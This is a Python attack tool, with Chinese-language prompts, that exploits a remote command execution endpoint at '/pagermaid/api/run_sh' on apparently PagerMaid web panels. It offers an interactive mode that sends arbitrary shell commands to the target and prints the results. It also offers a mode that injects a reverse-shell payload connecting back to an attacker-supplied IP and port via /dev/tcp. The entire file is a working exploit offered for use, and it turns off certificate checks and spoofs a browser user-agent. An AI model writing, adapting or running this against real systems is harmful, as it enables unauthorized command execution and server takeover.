import argparse
import textwrap
import warnings
import requests
import urllib3




def main():
    urllib3.disable_warnings()
    warnings.filterwarnings("ignore")
    parser = argparse.ArgumentParser(description="一个代码执行工具",
                                     formatter_class=argparse.RawDescriptionHelpFormatter,
                                     epilog=textwrap.dedent('''示例：python 1111.py -u www.baidu.com '''))
    parser.add_argument("-u", "--url", dest="url", help="请输入要检测的url地址")
    args = parser.parse_args()
    if "http" not in args.url:
        args.url = f"http://{args.url}"
    check(args.url)



def check(url):
    moshi=input("反弹shell/getshell(U/I):")
    if moshi.upper()=='I':
        while 1:
            cmd=input(">>")
            u = f"{url}/pagermaid/api/run_sh?cmd={cmd}"
            headers = {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:138.0) Gecko/20100101 Firefox/138.0'
            }
            a = requests.get(url=u, headers=headers, verify=False,timeout=5)
            a.encoding = 'utf-8'
            html = a.text
            b = a.status_code
            if b == 200:
                    print(html)
    elif moshi.upper()=='U':
        ip=input("IP:")
        port=input("PORT:")
        u = f"{url}/pagermaid/api/run_sh?cmd=sh -i >& /dev/tcp/{ip}/{port} 0>&1"
        headers = {
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:138.0) Gecko/20100101 Firefox/138.0'
        }
        a = requests.get(url=u, headers=headers, verify=False, timeout=5)
        print(a.text)




if __name__ == '__main__':
    banner = '''
    $$\                                                                   
$$ |                                                                  
$$$$$$$\   $$$$$$\   $$$$$$\  $$\   $$\  $$$$$$\  $$$$$$$\   $$$$$$\  
$$  __$$\  \____$$\ $$  __$$\ $$ |  $$ |$$  __$$\ $$  __$$\ $$  __$$\ 
$$ |  $$ | $$$$$$$ |$$ /  $$ |$$ |  $$ |$$ /  $$ |$$ |  $$ |$$ /  $$ |
$$ |  $$ |$$  __$$ |$$ |  $$ |$$ |  $$ |$$ |  $$ |$$ |  $$ |$$ |  $$ |
$$ |  $$ |\$$$$$$$ |\$$$$$$  |\$$$$$$$ |\$$$$$$  |$$ |  $$ |\$$$$$$$ |
\__|  \__| \_______| \______/  \____$$ | \______/ \__|  \__| \____$$ |
                              $$\   $$ |                    $$\   $$ |
                              \$$$$$$  |                    \$$$$$$  |
                               \______/                      \______/ 

    '''
    print(banner)
    main()

